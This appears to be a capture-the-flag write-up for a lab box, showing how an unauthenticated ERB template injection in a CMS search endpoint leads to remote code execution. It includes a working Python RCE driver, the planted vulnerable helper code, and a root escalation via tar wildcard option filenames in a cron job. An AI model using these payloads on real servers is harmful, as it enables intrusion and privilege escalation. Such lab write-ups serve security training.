## The box

Broodmother is a medium Linux machine running a Camaleon CMS site with a staff search panel on a second vhost. The whole chain lives in one endpoint: the panel renders search terms through an ERB template without sanitizing them, and the root path is a tar wildcard trap in a root cron job. No interactive shell needed at any point. 50 points, both flags.

## Recon

The box exposes the CMS on port 80 behind nginx. Two vhosts answer: the main site and panel.broodmother.ulfr, a records lookup panel for staff. Directory hunting on the panel found the interesting endpoint quickly, an /ajax route that takes a search string s and echoes it back inside a "no results" message.

```bash
$ nmap -Pn -p- --min-rate 2000 -T4 10.10.97.62
PORT   STATE SERVICE
80/tcp open  http
Nmap done: 1 IP address (1 host up) scanned in 38.19 seconds
$ curl -s http://panel.broodmother.ulfr/ajax
(no output, endpoint wants a parameter)
$ curl -s "http://panel.broodmother.ulfr/ajax?s=test"
<p>No results found for test</p>
```

![nmap and the panel ajax endpoint](images/broodmother/t1_recon.png)

## The vulnerable code

The /ajax endpoint comes from a search plugin planted in the host app, not the stock Camaleon gem. The helper lives at /opt/broodmother/cms/app/apps/plugins/cama_live_search/cama_live_search_helper.rb and the search term is interpolated straight into the render string:

```bash
def cama_live_search_on_ajax(r)
  return unless params[:s].present?

  query = params[:s].to_s
  posts = current_site.the_posts.where("title LIKE ?", "%#{query}%").limit(10)

  items = posts.map do |post|
    "<li><a href='#{post.the_url}'>#{post.title}</a></li>"
  end.join

  if items.present?
    r[:render_text] = "<ul class='search-results'>#{items}</ul><p>#{posts.size} results for #{query}</p>"
  else
    r[:render_text] = "<p>No results found for #{query}</p>"   # <-- the sink
  end
end
```

Camaleon renders that string through its ERB pipeline, so anything between ERB tags in the search term gets evaluated. The endpoint is unauthenticated, which makes the whole box reachable with curl alone.

## The arithmetic test

The classic probe settles it. <%= 7*7 %> comes back as 49:

```bash
$ curl -g "http://panel.broodmother.ulfr/ajax?s=%3C%25%3D7*7%25%3E"
<p>No results found for 49</p>
```

![the panel evaluating 7 times 7 as 49 in a real browser](images/broodmother/ssti_49_browser.png)

That confirms Ruby ERB execution. The <%= %> form HTML escapes its output, which is why command output through it comes back mangled, but backticks inside the expression still run commands and the result comes back through the same reflection.

## RCE and the user flag

A small wrapper turns that into a one line RCE. The full driver:

```bash
#!/usr/bin/env python3
# erbrce.py - one line RCE through the ERB reflection
import sys, html, urllib.request, urllib.parse

IP = sys.argv[1] if len(sys.argv) > 1 else "10.10.97.62"
cmd = sys.argv[-1]
bt = "%60"
payload = "%3C%25%3D" + bt + urllib.parse.quote(cmd, safe="") + bt + "%25%3E"
url = f"http://{IP}/ajax?s=" + payload
req = urllib.request.Request(url, headers={"Host": "panel.broodmother.ulfr"})
body = urllib.request.urlopen(req, timeout=30).read().decode(errors="replace")
m = body.split("No results found for ", 1)
out = html.unescape(m[1].replace("</p>", "")) if len(m) > 1 else body
print(out)
```

```bash
$ python3 erbrce.py 10.10.97.62 "id; hostname"
uid=1000(camaleon) gid=1000(camaleon) groups=1000(camaleon)
$ python3 erbrce.py 10.10.97.62 "cat /home/camaleon/user.txt"
nestcon{broodmother_user_72c56380322b}
```

![command execution reflected in the browser](images/broodmother/rce_id_browser.png)

## Root, tar wildcards in a root cron

As camaleon, the first thing that stands out in /etc/crontab is a backup job:

```bash
$ python3 erbrce.py 10.10.97.62 "grep backup /etc/crontab"
*/2 * * * * root /opt/backups/site_backup.sh
$ python3 erbrce.py 10.10.97.62 "cat /opt/backups/site_backup.sh"
#!/bin/bash
cd /opt/broodmother/cms/public/media
tar czf /opt/backups/media_backup.tar.gz *
```

Root tars the media directory every two minutes with a bare asterisk. The media directory is the CMS upload folder and camaleon can write to it. A bare wildcard glob in tar is a well known trap, because tar parses certain filenames as options:

```bash
$ cd /opt/broodmother/cms/public/media
$ printf '#!/bin/sh\ncat /root/root.txt > /tmp/rf\nchmod 644 /tmp/rf\n' > x.sh
$ touch -- '--checkpoint=1'
$ touch -- '--checkpoint-action=exec=sh x.sh'
$ ls -la
-rw-r--r-- 1 camaleon camaleon  0 --checkpoint-action=exec=sh x.sh
-rw-r--r-- 1 camaleon camaleon  0 --checkpoint=1
-rw-r--r-- 1 camaleon camaleon 57 x.sh
```

x.sh is my script. When the cron fires, tar hits the file literally named --checkpoint=1, starts printing checkpoints, and at checkpoint one it executes the action from the second planted filename, which runs sh x.sh as root. Two minutes later:

```bash
$ python3 erbrce.py 10.10.97.62 "cat /tmp/rf"
nestcon{broodmother_root_1342b8d94eba}
```

![planting the wildcard filenames and reading the root flag two minutes later](images/broodmother/t3_root.png)

## Flags and cleanup

```bash
user  nestcon{broodmother_user_72c56380322b}
root  nestcon{broodmother_root_1342b8d94eba}
```

Cleanup is deleting the two option-looking filenames and x.sh from the media directory. The whole chain works through the ERB reflection, no shells, no uploaded files by hand, just template evaluation and a cron job that trusts a wildcard.

## Custom PoCs used in this writeup

- [poc/broodmother/erbrce.py](poc/broodmother/erbrce.py)
